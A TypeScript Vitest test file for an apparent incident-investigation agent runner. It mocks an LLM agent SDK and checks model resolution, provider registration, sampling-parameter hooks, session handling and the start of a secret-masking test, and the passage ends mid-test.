import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import {
  AgentRunner,
  extractSkillNameFromReadPath,
  mapThinkingLevel,
  OPENROUTER_ATTRIBUTION_HEADERS,
  openRouterAttributionEnabled,
  resolveModel,
  finalAssistantText,
  type ExecuteParams,
  type ResumeParams,
} from "../src/agent-runner.js";
import type { LLMSettings, ThinkingLevel, ProxyConfig } from "../src/types.js";

// ---------------------------------------------------------------------------
// Mock the pi-mono SDK modules
// ---------------------------------------------------------------------------

// Session mock that captures all calls
function createMockSession() {
  const subscribers: Array<(event: any) => void> = [];
  return {
    sessionId: "mock-session-123",
    // Mirrors AgentSession.agent, on which createAgentSession installs its own
    // onPayload (the `before_provider_request` extension dispatch).
    agent: { onPayload: undefined as undefined | ((p: unknown, m: unknown) => unknown) },
    subscribe: vi.fn((listener: (event: any) => void) => {
      subscribers.push(listener);
      return () => {
        const idx = subscribers.indexOf(listener);
        if (idx >= 0) subscribers.splice(idx, 1);
      };
    }),
    prompt: vi.fn(async (_text: string) => {
      // Simulate events: message_update with text_delta, then turn_end
      for (const sub of subscribers) {
        sub({
          type: "message_update",
          message: {},
          assistantMessageEvent: {
            type: "text_delta",
            contentIndex: 0,
            delta: "Analysis complete.",
            partial: {},
          },
        });
      }
      for (const sub of subscribers) {
        sub({
          type: "turn_end",
          message: {
            role: "assistant",
            usage: { totalTokens: 1500, input: 1000, output: 500 },
          },
          toolResults: [],
        });
      }
    }),
    abort: vi.fn(async () => {}),
    setModel: vi.fn(async (_model: any) => {}),
    setThinkingLevel: vi.fn((_level: string) => {}),
    messages: [
      { role: "assistant", stopReason: "stop", content: [{ type: "text", text: "Analysis complete." }] },
    ] as any[],
    _emitEvent: (event: any) => {
      for (const sub of subscribers) {
        sub(event);
      }
    },
    _subscribers: subscribers,
  };
}

let mockSession = createMockSession();
let createAgentSessionCalls: any[] = [];
// Provider ids pi ships itself; anything else needs an explicit registration
// before auth can resolve. Confirmed against the live SDK.
const PI_BUILTIN_PROVIDERS = new Set([
  "openai",
  "anthropic",
  "google",
  "openrouter",
  "nvidia",
  "minimax",
  "ant-ling",
]);
let registeredProviders: string[] = [];

// Records the options of every GatewayClient the runner builds, so tests can
// check what reaches the gateway (incident id, run id, allowlist).
const gatewayClientOptions = vi.hoisted(() => [] as any[]);
vi.mock("../src/gateway-client.js", async (importOriginal) => {
  const mod = await importOriginal<typeof import("../src/gateway-client.js")>();
  class RecordingGatewayClient extends mod.GatewayClient {
    constructor(options: import("../src/gateway-client.js").GatewayClientOptions) {
      super(options);
      gatewayClientOptions.push(options);
    }
  }
  return { ...mod, GatewayClient: RecordingGatewayClient };
});

vi.mock("@earendil-works/pi-coding-agent", () => {
  return {
    createAgentSession: vi.fn(async (opts: any) => {
      createAgentSessionCalls.push(opts);
      return { session: mockSession, extensionsResult: {} };
    }),
    AgentSession: vi.fn(),
    ModelRuntime: {
      create: vi.fn(async () => {
        // Mirrors the real ModelRuntime: pi's Models.getAuth resolves only for
        // providers present in the registry, regardless of stored credentials
        // (`if (!providers.get(id)) return undefined`). Verified against the
        // live SDK — every Akmatori provider except "custom" is a pi built-in.
        const registered = new Set<string>();
        return {
          setRuntimeApiKey: vi.fn(async () => {}),
          registerProvider: vi.fn((id: string) => {
            registered.add(id);
            registeredProviders.push(id);
          }),
          getAuth: vi.fn(async (model: any) =>
            PI_BUILTIN_PROVIDERS.has(model?.provider) || registered.has(model?.provider)
              ? { auth: { apiKey: "resolved" } }
              : undefined,
          ),
        };
      }),
    },
    SessionManager: {
      inMemory: vi.fn(() => ({
        newSession: vi.fn(),
        getSessionId: vi.fn(() => "mock-session-123"),
        getSessionFile: vi.fn(() => undefined),
      })),
      create: vi.fn(() => ({
        newSession: vi.fn(),
        getSessionId: vi.fn(() => "mock-session-123"),
        getSessionFile: vi.fn(() => undefined),
      })),
      continueRecent: vi.fn(() => ({
        newSession: vi.fn(),
        getSessionId: vi.fn(() => "mock-session-123"),
        getSessionFile: vi.fn(() => undefined),
      })),
      open: vi.fn(() => ({
        newSession: vi.fn(),
        getSessionId: vi.fn(() => "mock-session-123"),
        getSessionFile: vi.fn(() => undefined),
      })),
    },
    SettingsManager: {
      inMemory: vi.fn(() => ({})),
      create: vi.fn(() => ({})),
    },
    DefaultResourceLoader: vi.fn().mockImplementation(function () {
      return {
        reload: vi.fn(async () => {}),
        getSkills: vi.fn(() => ({ skills: [], diagnostics: [] })),
        getPrompts: vi.fn(() => ({ prompts: [], diagnostics: [] })),
        getThemes: vi.fn(() => ({ themes: [], diagnostics: [] })),
        getExtensions: vi.fn(() => ({})),
        getAgentsFiles: vi.fn(() => ({ agentsFiles: [] })),
        getSystemPrompt: vi.fn(() => undefined),
        getAppendSystemPrompt: vi.fn(() => []),
        getPathMetadata: vi.fn(() => new Map()),
        extendResources: vi.fn(),
      };
    }),
    createCodemodeExtension: vi.fn((opts: any) => ({ __codemodeFactory: true, opts })),
    createBashToolDefinition: vi.fn((_cwd: string, _opts?: any) => ({
      name: "bash",
      label: "Bash",
      description: "Execute bash commands",
      parameters: {},
      execute: vi.fn(),
      _spawnHookOpts: _opts,
    })),
    defineTool: vi.fn((tool: any) => tool),
    getAgentDir: vi.fn(() => "/tmp/mock-agent-dir"),
  };
});

vi.mock("@earendil-works/pi-ai/providers/all", async () => {
  const { catalogModels } = await import("./catalog-fixture.js");
  return {
    getBuiltinModel: vi.fn((provider: string, modelId: string) => {
      // Return a mock model for known combinations
      if (provider === "anthropic" && modelId === "claude-sonnet-4-5-20250929") {
        return {
          id: "claude-sonnet-4-5-20250929",
          name: "Claude Sonnet 4.5",
          api: "anthropic-messages",
          provider: "anthropic",
          baseUrl: "https://api.anthropic.com",
          reasoning: true,
          input: ["text", "image"],
          cost: { input: 3, output: 15, cacheRead: 0.3, cacheWrite: 3.75 },
          contextWindow: 200000,
          maxTokens: 16384,
        };
      }
      if (provider === "openai" && modelId === "gpt-4o") {
        return {
          id: "gpt-4o",
          name: "GPT-4o",
          api: "openai-responses",
          provider: "openai",
          baseUrl: "https://api.openai.com/v1",
          reasoning: false,
          input: ["text", "image"],
          cost: { input: 2.5, output: 10, cacheRead: 1.25, cacheWrite: 0 },
          contextWindow: 128000,
          maxTokens: 16384,
        };
      }
      // MiniMax-M3 is a built-in in pi-ai 0.78.1 using api:anthropic-messages
      // but WITHOUT forceAdaptiveThinking in the SDK registry. We deliberately
      // do not include the flag here to match the real SDK state and let tests
      // verify that resolveModel merges it in for the minimax provider.
      if (provider === "minimax" && modelId === "MiniMax-M3-builtin-mock") {
        return {
          id: "MiniMax-M3-builtin-mock",
          name: "MiniMax-M3",
          api: "anthropic-messages",
          provider: "minimax",
          baseUrl: "https://api.minimax.io/anthropic",
          reasoning: true,
          input: ["text", "image"],
          cost: { input: 0.6, output: 2.4, cacheRead: 0.12, cacheWrite: 0 },
          contextWindow: 512000,
          maxTokens: 128000,
          // compat intentionally omitted — no forceAdaptiveThinking in registry
        };
      }
      // Simulate pi-ai behavior where unknown models may return undefined
      // instead of throwing (observed for custom providers).
      if (provider === "custom" && modelId === "my-model-undefined-return") {
        return undefined as any;
      }
      // Unknown model - throw to trigger fallback
      throw new Error(`Unknown model: ${provider}/${modelId}`);
    }),
    getBuiltinModels: vi.fn((provider: string) =>
      provider === "openai-codex"
        ? [{
            id: "gpt-6.1-sol",
            name: "GPT-6.1 Sol",
            api: "openai-codex-responses",
            provider: "openai-codex",
            baseUrl: "https://chatgpt.com/backend-api",
            reasoning: true,
            input: ["text"],
            cost: { input: 1, output: 1, cacheRead: 0, cacheWrite: 0 },
            contextWindow: 272000,
            maxTokens: 128000,
          }]
        : catalogModels(provider),
    ),
  };
});


// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

async function waitForCondition(fn: () => boolean, timeoutMs = 1000): Promise<void> {
  const deadline = Date.now() + timeoutMs;
  while (!fn()) {
    if (Date.now() > deadline) throw new Error("Timed out waiting for condition");
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
}

function makeLLMSettings(overrides?: Partial<LLMSettings>): LLMSettings {
  return {
    provider: "anthropic",
    api_key: "sk-test-key-123",
    model: "claude-sonnet-4-5-20250929",
    thinking_level: "medium",
    ...overrides,
  };
}

function makeExecuteParams(overrides?: Partial<ExecuteParams>): ExecuteParams {
  return {
    incidentId: "inc-001",
    task: "Investigate high CPU on web-01",
    llmSettings: makeLLMSettings(),
    workDir: "/tmp/workspace",
    onOutput: vi.fn(),
    ...overrides,
  };
}

function makeResumeParams(overrides?: Partial<ResumeParams>): ResumeParams {
  return {
    incidentId: "inc-001",
    sessionId: "mock-session-123",
    message: "Check disk usage too",
    llmSettings: makeLLMSettings(),
    workDir: "/tmp/workspace",
    onOutput: vi.fn(),
    ...overrides,
  };
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

describe("mapThinkingLevel", () => {
  it("should keep 'off' as 'off' so pi-mono omits reasoning_effort", () => {
    expect(mapThinkingLevel("off")).toBe("off");
  });

  it("should map 'minimal' to 'minimal'", () => {
    expect(mapThinkingLevel("minimal")).toBe("minimal");
  });

  it("should map 'low' to 'low'", () => {
    expect(mapThinkingLevel("low")).toBe("low");
  });

  it("should map 'medium' to 'medium'", () => {
    expect(mapThinkingLevel("medium")).toBe("medium");
  });

  it("should map 'high' to 'high'", () => {
    expect(mapThinkingLevel("high")).toBe("high");
  });

  it("should map 'xhigh' to 'xhigh'", () => {
    expect(mapThinkingLevel("xhigh")).toBe("xhigh");
  });

  it("should default to 'medium' for unknown values", () => {
    expect(mapThinkingLevel("unknown" as ThinkingLevel)).toBe("medium");
  });
});

describe("resolveModel", () => {
  it("should return model from pi-ai registry for known provider/model", () => {
    const model = resolveModel("anthropic", "claude-sonnet-4-5-20250929");
    expect(model.id).toBe("claude-sonnet-4-5-20250929");
    expect(model.provider).toBe("anthropic");
    expect(model.api).toBe("anthropic-messages");
  });

  it("should return model from pi-ai registry for OpenAI", () => {
    const model = resolveModel("openai", "gpt-4o");
    expect(model.id).toBe("gpt-4o");
    expect(model.provider).toBe("openai");
  });

  it("should create custom model spec for unknown provider/model", () => {
    const model = resolveModel("custom", "my-model", "https://my-api.example.com");
    expect(model.id).toBe("my-model");
    // Not "custom": the runtime credential and provider registration are
    // keyed by "akmatori-custom" (runtimeProviderId).
    expect(model.provider).toBe("akmatori-custom");
    expect(model.api).toBe("openai-completions");
    expect(model.baseUrl).toBe("https://my-api.example.com");
  });

  // A model missing from the catalog must never get an empty base URL: the
  // OpenAI client turns "" into api.openai.com, which would send another
  // provider's key and the incident text to OpenAI.
  it.each([
    ["ant-ling", "Ling-retired-1T", "https://api.ant-ling.com/v1"],
    ["nvidia", "meta/llama-retired-70b", "https://integrate.api.nvidia.com/v1"],
    ["openrouter", "vendor/new-model", "https://openrouter.ai/api/v1"],
    ["minimax", "MiniMax-unlisted", "https://api.minimax.io/anthropic"],
  ])("gives an unlisted %s model the provider's catalog base URL", (provider, modelId, url) => {
    expect(resolveModel(provider, modelId).baseUrl).toBe(url);
  });

  // The SDK behind the API belongs to this provider: an empty URL keeps the
  // SDK default and its env overrides (GOOGLE_GEMINI_BASE_URL for Gemini).
  it.each([
    ["anthropic", "claude-unlisted"],
    ["google", "gemini-unlisted"],
    ["openai", "gpt-unlisted"],
  ])("leaves the SDK default for an unlisted %s model", (provider, modelId) => {
    expect(resolveModel(provider, modelId).baseUrl).toBe("");
  });

  it("keeps the operator's base URL for an unlisted model", () => {
    expect(resolveModel("ant-ling", "Ling-retired-1T", "https://ling.internal/v1").baseUrl).toBe(
      "https://ling.internal/v1",
    );
  });

  it("throws instead of guessing an endpoint when there is no catalog URL", () => {
    expect(() => resolveModel("custom", "my-model")).toThrow(/No base URL for custom\/my-model/);
    expect(() => resolveModel("custom", "my-model", "")).toThrow(/No base URL/);
  });

  // The resolved model's provider must match the id the parent runtime's
  // credential and provider registration use.
  it("should resolve custom models under the runtime provider id", () => {
    const model = resolveModel("custom", "deepseek-ai/DeepSeek-V4-Flash", "https://e.example/v1");
    expect(`${model.provider}/${model.id}`).toBe("akmatori-custom/deepseek-ai/DeepSeek-V4-Flash");
  });

  it("should leave built-in provider ids untouched", () => {
    expect(resolveModel("anthropic", "claude-sonnet-5").provider).toBe("anthropic");
    expect(resolveModel("nvidia", "meta/llama-3.3-70b-instruct").provider).toBe("nvidia");
  });

  it("should create custom model spec when getModel returns undefined", () => {
    const model = resolveModel("custom", "my-model-undefined-return", "https://my-api.example.com");
    expect(model.id).toBe("my-model-undefined-return");
    expect(model.provider).toBe("akmatori-custom");
    expect(model.api).toBe("openai-completions");
    expect(model.baseUrl).toBe("https://my-api.example.com");
  });

  it("should create custom model spec for openrouter", () => {
    const model = resolveModel("openrouter", "anthropic/claude-3.5-sonnet");
    expect(model.id).toBe("anthropic/claude-3.5-sonnet");
    expect(model.provider).toBe("openrouter");
    expect(model.api).toBe("openai-completions");
  });

  it("should disable long cache retention for unknown custom endpoints", () => {
    // Many OpenAI-compatible gateways (e.g. Envoy AI Gateway) reject
    // prompt_cache_key / prompt_cache_retention with a 400, which pi-ai's
    // overflow detector then misclassifies as a context overflow.
    const model = resolveModel("custom", "my-model", "https://my-api.example.com");
    expect((model as { compat?: { supportsLongCacheRetention?: boolean } }).compat?.supportsLongCacheRetention).toBe(false);
  });

  it("should send instructions as role system for custom endpoints", () => {
    // pi-ai sends role "developer" for a reasoning model on an unrecognized
    // URL; gcore's DeepSeek gateway dropped it, so one-shot calls had no
    // system prompt at all.
    const model = resolveModel("custom", "my-model", "https://my-api.example.com");
    expect((model as { compat?: { supportsDeveloperRole?: boolean } }).compat?.supportsDeveloperRole).toBe(false);
  });

  it("should not send store to custom endpoints", () => {
    // LiteLLM rejects `store` for ollama_chat/ models with 400
    // UnsupportedParamsError unless the proxy sets drop_params.
    const model = resolveModel("custom", "my-model", "http://litellm:4000/v1");
    expect((model as { compat?: { supportsStore?: boolean } }).compat?.supportsStore).toBe(false);
  });

  it("should not force-disable long cache retention for openrouter", () => {
    const model = resolveModel("openrouter", "anthropic/claude-3.5-sonnet");
    expect((model as { compat?: { supportsLongCacheRetention?: boolean } }).compat?.supportsLongCacheRetention).toBeUndefined();
  });

  it("should use correct API type for known provider with unknown model", () => {
    const model = resolveModel("google", "gemini-new-model");
    expect(model.api).toBe("google-generative-ai");
    expect(model.provider).toBe("google");
  });

  it("should set forceAdaptiveThinking for minimax (anthropic-messages apiType)", () => {
    const model = resolveModel("minimax", "minimax-unknown-model");
    expect(model.api).toBe("anthropic-messages");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBe(true);
  });

  it("should NOT set forceAdaptiveThinking for unknown native Anthropic model (falls through to synthesized spec)", () => {
    // Native Anthropic models must not receive forceAdaptiveThinking even when the
    // model is not in the SDK registry. Only ADAPTIVE_THINKING_REQUIRED_PROVIDERS
    // (e.g. minimax) need it. Setting it on Anthropic models sends the wrong
    // thinking wire format to Anthropic's endpoint.
    const model = resolveModel("anthropic", "claude-hypothetical-future-model");
    expect(model.api).toBe("anthropic-messages");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBeUndefined();
  });

  it("should not set forceAdaptiveThinking for custom (openai-completions apiType)", () => {
    const model = resolveModel("custom", "my-model", "https://my-api.example.com");
    expect(model.api).toBe("openai-completions");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBeUndefined();
  });

  it("should not set forceAdaptiveThinking for openrouter (openai-completions apiType)", () => {
    const model = resolveModel("openrouter", "some/model");
    expect(model.api).toBe("openai-completions");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBeUndefined();
  });

  it("should use openai-completions api for nvidia provider", () => {
    const model = resolveModel("nvidia", "meta/llama-3.3-70b-instruct");
    expect(model.api).toBe("openai-completions");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBeUndefined();
  });

  it("should use openai-completions api for ant-ling provider", () => {
    const model = resolveModel("ant-ling", "Ling-2.6-1T");
    expect(model.api).toBe("openai-completions");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBeUndefined();
  });

  // Saved configurations on models that pi 1.5–1.7 dropped from its catalog
  // keep their pi 1.4.0 request shape.
  it("keeps pi 1.4.0 capabilities for retired catalog models", () => {
    const o4 = resolveModel("openai", "o4-mini");
    expect(o4.reasoning).toBe(true);
    expect(o4.maxTokens).toBe(100_000);
    expect(o4.thinkingLevelMap?.minimal).toBeNull();

    const ling = resolveModel("ant-ling", "Ling-2.6-flash");
    expect(ling.reasoning).toBe(false);
    expect(ling.maxTokens).toBe(65_536);

    const nemotron = resolveModel("nvidia", "nvidia/llama-3.1-nemotron-70b-instruct");
    expect(nemotron.reasoning).toBe(false);
    expect(nemotron.maxTokens).toBe(8192);

    // Dropped in pi 1.8–1.9: pi 1.7.0's limits, image input, prices and cache tiers.
    const sonnet45 = resolveModel("anthropic", "claude-sonnet-4-5");
    expect(sonnet45.maxTokens).toBe(64_000);
    expect(sonnet45.contextWindow).toBe(200_000);
    expect(sonnet45.input).toContain("image");
    expect(sonnet45.cost.input).toBe(3);
    expect(sonnet45.promptCache).toEqual({ short: 300, long: 3600 });

    const gemini25 = resolveModel("openrouter", "google/gemini-2.5-pro");
    expect(gemini25.contextWindow).toBe(1_048_576);
    expect(gemini25.maxTokens).toBe(65_536);
    expect(gemini25.cost.input).toBe(1.25);

    // Dropped in pi 1.12.0: pi 1.9.1's limits, prices and effort map.
    const gpt5mini = resolveModel("openai", "gpt-5-mini");
    expect(gpt5mini.contextWindow).toBe(400_000);
    expect(gpt5mini.maxTokens).toBe(128_000);
    expect(gpt5mini.input).toContain("image");
    expect(gpt5mini.cost.input).toBe(0.25);
    expect(gpt5mini.thinkingLevelMap?.off).toBeNull();
    expect(gpt5mini.thinkingLevelMap?.xhigh).toBeNull();

    const gpt5 = resolveModel("openai", "gpt-5");
    expect(gpt5.maxTokens).toBe(128_000);
    expect(gpt5.cost.input).toBe(1.25);
    expect(gpt5.cost.cacheRead).toBe(0.125);
    expect(resolveModel("openai", "gpt-5-nano").cost.output).toBe(0.4);

    // GPT-5 Pro accepts only high effort.
    const gpt5pro = resolveModel("openai", "gpt-5-pro");
    expect(gpt5pro.contextWindow).toBe(400_000);
    expect(gpt5pro.cost.output).toBe(120);
    expect(gpt5pro.thinkingLevelMap).toMatchObject({ off: null, minimal: null, low: null, medium: null, high: "high" });

    for (const id of ["o3", "o3-pro"]) {
      const o3 = resolveModel("openai", id);
      expect(o3.contextWindow).toBe(200_000);
      expect(o3.maxTokens).toBe(100_000);
      expect(o3.input).toContain("image");
      expect(o3.thinkingLevelMap).toMatchObject({ off: null, minimal: null, low: "low" });
    }
    expect(resolveModel("openai", "o3-pro").cost.input).toBe(20);

    // Dropped from OpenRouter / NVIDIA in pi 1.12.0: pi 1.9.1's catalog values.
    const orPro = resolveModel("openrouter", "openai/gpt-5-pro");
    expect(orPro.baseUrl).toBe("https://openrouter.ai/api/v1");
    expect(orPro.contextWindow).toBe(400_000);
    expect(orPro.maxTokens).toBe(128_000);
    expect(orPro.input).toContain("image");
    expect(orPro.cost.output).toBe(120);
    expect(orPro.thinkingLevelMap).toMatchObject({ off: null, minimal: null, low: null, medium: null, high: "high" });
    expect((orPro.compat as any)?.thinkingFormat).toBe("openrouter");
    for (const id of ["openai/o3", "openai/o3-pro"]) {
      const o3 = resolveModel("openrouter", id);
      expect(o3.contextWindow).toBe(200_000);
      expect(o3.maxTokens).toBe(100_000);
      expect(o3.input).toContain("image");
      expect(o3.thinkingLevelMap).toMatchObject({ off: null, minimal: "minimal", xhigh: null });
    }
    // pi 1.9.1's cache prices, so cached tokens still count toward cost_usd.
    expect(resolveModel("openrouter", "openai/o3").cost).toMatchObject({ cacheRead: 0.5, cacheWrite: 0 });
    expect(resolveModel("openrouter", "z-ai/glm-4.5").cost.cacheRead).toBe(0.11);
    expect(resolveModel("openrouter", "~google/gemini-hydrogen-latest").cost).toMatchObject({
      input: 1.5,
      cacheRead: 0.075,
      cacheWrite: 0.083333,
    });
    expect(resolveModel("openrouter", "tencent/hy3").thinkingLevelMap).toMatchObject({ off: "none", minimal: null, medium: null });
    // Same efforts as a synthesized spec: no map, but limits and image input kept.
    const glm45v = resolveModel("openrouter", "z-ai/glm-4.5v");
    expect(glm45v.thinkingLevelMap).toBeUndefined();
    expect(glm45v.input).toContain("image");
    expect(glm45v.maxTokens).toBe(16_384);
    expect(glm45v.contextWindow).toBe(65_536);

    const mistral = resolveModel("nvidia", "mistralai/mistral-large-4-1t-a52b");
    expect(mistral.baseUrl).toBe("https://integrate.api.nvidia.com/v1");
    expect(mistral.contextWindow).toBe(262_144);
    expect(mistral.maxTokens).toBe(262_144);
    expect(mistral.input).toContain("image");
    expect((mistral.compat as any)?.maxTokensField).toBe("max_tokens");

    const unknown = resolveModel("ant-ling", "Ling-retired-1T");
    expect(unknown.reasoning).toBe(true);
    expect(unknown.maxTokens).toBe(16_384);
  });

  it("should set forceAdaptiveThinking for MiniMax-M3 built-in (anthropic-messages, no compat in SDK registry)", () => {
    // MiniMax-M3 is a built-in in pi-ai 0.78.1 using api:anthropic-messages but
    // without forceAdaptiveThinking in the registry. resolveModel must merge the
    // flag before returning so the effort-based adaptive thinking path is used
    // instead of budget-based thinking with the interleaved-thinking beta header.
    const model = resolveModel("minimax", "MiniMax-M3");
    expect(model.api).toBe("anthropic-messages");
    expect(model.provider).toBe("minimax");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBe(true);
  });

  it("should NOT set forceAdaptiveThinking on a native Anthropic built-in that the SDK left unmarked", () => {
    // claude-sonnet-4-5-20250929 is in the SDK built-in registry without
    // forceAdaptiveThinking. The fix at line 165 must NOT add it for native
    // Anthropic models — only for providers in ADAPTIVE_THINKING_REQUIRED_PROVIDERS
    // (currently minimax). Forcing the flag on unmarked Anthropic models would
    // send the wrong thinking wire format to Anthropic's endpoint.
    const model = resolveModel("anthropic", "claude-sonnet-4-5-20250929");
    expect(model.api).toBe("anthropic-messages");
    expect(model.provider).toBe("anthropic");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBeUndefined();
  });

  it("should set forceAdaptiveThinking when getModel returns a MiniMax built-in without the flag", () => {
    // Uses the mock for "MiniMax-M3-builtin-mock" which returns a genuine
    // built-in-style model for the minimax provider WITHOUT forceAdaptiveThinking.
    // resolveModel must merge the flag via the built-in path (not the synthesized
    // fallback) so that in production — where MiniMax-M3 IS in the registry —
    // the parent session uses the correct adaptive thinking wire format.
    const model = resolveModel("minimax", "MiniMax-M3-builtin-mock");
    expect(model.api).toBe("anthropic-messages");
    expect(model.provider).toBe("minimax");
    expect((model as { compat?: { forceAdaptiveThinking?: boolean } }).compat?.forceAdaptiveThinking).toBe(true);
  });
});

describe("AgentRunner", () => {
  let runner: AgentRunner;
  const originalEnv = { ...process.env };

  beforeEach(() => {
    vi.clearAllMocks();
    mockSession = createMockSession();
    createAgentSessionCalls = [];
    registeredProviders = [];
    runner = new AgentRunner({ mcpGatewayUrl: "http://mcp-gateway:8080" });
    // Reset env (both case variants — proxy.ts syncs both)
    delete process.env.HTTP_PROXY;
    delete process.env.HTTPS_PROXY;
    delete process.env.NO_PROXY;
    delete process.env.http_proxy;
    delete process.env.https_proxy;
    delete process.env.no_proxy;
  });

  afterEach(() => {
    // Restore env in place: vi.unstubAllEnvs() deletes from the original process.env object,
    // so replacing that object would leak stubbed variables into later tests.
    for (const key of Object.keys(process.env)) {
      if (!(key in originalEnv)) delete process.env[key];
    }
    Object.assign(process.env, originalEnv);
  });

  // -----------------------------------------------------------------------
  // execute
  // -----------------------------------------------------------------------

  describe("execute", () => {
    it("should create a session with correct parameters", async () => {
      const params = makeExecuteParams();
      await runner.execute(params);

      expect(createAgentSessionCalls).toHaveLength(1);
      const opts = createAgentSessionCalls[0];
      expect(opts.cwd).toBe("/tmp/workspace");
      expect(opts.model.id).toBe("claude-sonnet-4-5-20250929");
      expect(opts.thinkingLevel).toBe("medium");
    });

    // Regression: pi resolves auth via the provider registry, not the credential
    // store, so setRuntimeApiKey alone leaves a non-built-in provider
    // unauthenticated. A custom endpoint failed its first turn with "No API key
    // found for custom" while the key sat unused in memory.
    it("should register a custom provider so its API key can resolve", async () => {
      await runner.execute(
        makeExecuteParams({
          llmSettings: {
            ...makeLLMSettings(),
            provider: "custom",
            model: "deepseek-ai/DeepSeek-V4-Flash",
            base_url: "https://endpoint.example.com/v1",
          },
        }),
      );

      expect(registeredProviders).toContain("akmatori-custom");

      const runtime = await (
        await import("@earendil-works/pi-coding-agent")
      ).ModelRuntime.create.mock.results.at(-1)!.value;
      // The provider entry must carry the operator's endpoint and the model,
      // otherwise pi has a provider it cannot route.
      const [, config] = (runtime.registerProvider as any).mock.calls[0];
      expect(config.baseUrl).toBe("https://endpoint.example.com/v1");
      expect(config.models[0].id).toBe("deepseek-ai/DeepSeek-V4-Flash");
      // Auth resolves once registered — the condition that was failing. The
      // lookup uses the runtime provider id, which is what the resolved model
      // carries.
      await expect(
        runtime.getAuth({ provider: "akmatori-custom", id: "deepseek-ai/DeepSeek-V4-Flash" }),
      ).resolves.toBeTruthy();
    });

    it("should survive a failing auth probe instead of breaking the run", async () => {
      const { ModelRuntime } = await import("@earendil-works/pi-coding-agent");
      (ModelRuntime.create as any).mockImplementationOnce(async () => ({
        setRuntimeApiKey: vi.fn(async () => {}),
        registerProvider: vi.fn(),
        getAuth: vi.fn(async () => {
          throw new Error("credential store unavailable");
        }),
      }));

      const result = await runner.execute(
        makeExecuteParams({ llmSettings: { ...makeLLMSettings(), provider: "anthropic" } }),
      );
      expect(result.error).toBeUndefined();
    });

    it("should not register providers pi already ships", async () => {
      await runner.execute(
        makeExecuteParams({ llmSettings: { ...makeLLMSettings(), provider: "anthropic" } }),
      );
      expect(registeredProviders).toEqual([]);
    });

    it("should not install a payload hook when no sampling params are configured", async () => {
      await runner.execute(makeExecuteParams());
      expect(mockSession.agent.onPayload).toBeUndefined();
    });

    it("should inject configured sampling params into the provider payload", async () => {
      await runner.execute(
        makeExecuteParams({
          llmSettings: { ...makeLLMSettings(), temperature: 0.2, top_p: 0.9, max_tokens: 8192 },
        }),
      );

      const hook = mockSession.agent.onPayload;
      expect(hook).toBeDefined();
      const patched = await hook!(
        { model: "claude-sonnet-4-5", max_tokens: 4096 },
        { api: "anthropic-messages", provider: "anthropic" },
      );
      expect(patched).toMatchObject({ temperature: 0.2, top_p: 0.9, max_tokens: 8192 });
    });

    it("should chain, not replace, the SDK's own payload hook", async () => {
      // createAgentSession installs an onPayload that dispatches the
      // before_provider_request extension event; clobbering it would silently
      // disable extension payload rewriting for the whole session.
      const upstream = vi.fn((payload: any) => ({ ...payload, taggedByExtension: true }));
      mockSession.agent.onPayload = upstream as any;

      await runner.execute(
        makeExecuteParams({ llmSettings: { ...makeLLMSettings(), temperature: 0.2 } }),
      );

      const patched = await mockSession.agent.onPayload!(
        { model: "claude-sonnet-4-5" },
        { api: "anthropic-messages", provider: "anthropic" },
      );
      expect(upstream).toHaveBeenCalledTimes(1);
      expect(patched).toMatchObject({ taggedByExtension: true, temperature: 0.2 });
    });

    it("should use incident ID as deterministic session ID for new sessions", async () => {
      const { SessionManager } = await import("@earendil-works/pi-coding-agent");
      const params = makeExecuteParams({ incidentId: "inc-uuid-abc-123" });
      await runner.execute(params);

      // SessionManager.create should have been called (not continueRecent)
      expect(SessionManager.create).toHaveBeenCalled();

      // newSession should have been called with the incident ID
      const mockSessionManager = (SessionManager.create as any).mock.results[
        (SessionManager.create as any).mock.results.length - 1
      ].value;
      expect(mockSessionManager.newSession).toHaveBeenCalledWith({ id: "inc-uuid-abc-123" });
    });

    it("should pass sessionDir to SessionManager.create for workspace isolation", async () => {
      const { SessionManager } = await import("@earendil-works/pi-coding-agent");
      const params = makeExecuteParams({ workDir: "/tmp/workspace" });
      await runner.execute(params);

      // SessionManager.create should receive workDir and sessionDir
      expect(SessionManager.create).toHaveBeenCalledWith(
        "/tmp/workspace",
        "/tmp/workspace/.sessions",
      );
    });

    it("should NOT call newSession with deterministic ID for resume", async () => {
      const { SessionManager } = await import("@earendil-works/pi-coding-agent");
      const params = makeResumeParams({ incidentId: "inc-resume-456" });
      await runner.resume(params);

      // continueRecent should have been called (not create)
      expect(SessionManager.continueRecent).toHaveBeenCalled();

      // newSession should NOT have been called (resume uses existing session)
      const mockSessionManager = (SessionManager.continueRecent as any).mock.results[
        (SessionManager.continueRecent as any).mock.results.length - 1
      ].value;
      expect(mockSessionManager.newSession).not.toHaveBeenCalled();
    });

    it("should pass sessionDir to SessionManager.continueRecent for resume", async () => {
      const { SessionManager } = await import("@earendil-works/pi-coding-agent");
      const params = makeResumeParams({ workDir: "/tmp/workspace" });
      await runner.resume(params);

      expect(SessionManager.continueRecent).toHaveBeenCalledWith(
        "/tmp/workspace",
        "/tmp/workspace/.sessions",
      );
    });

    it("should call session.prompt with the task", async () => {
      const params = makeExecuteParams({ task: "Check memory usage" });
      await runner.execute(params);

      expect(mockSession.prompt).toHaveBeenCalledWith("Check memory usage");
    });

    it("masks secrets in the first prompt and in a follow-up", async () => {
      await runner.execute(makeExecuteParams({ task: "Login fails with password=hunter2" }));
      await runner.resume(makeResumeParams({ message: "Try password=hunter2" }));
      const prompts = mockSession.prompt.mock.calls.map((call: unknown[]) => String(call[0]));
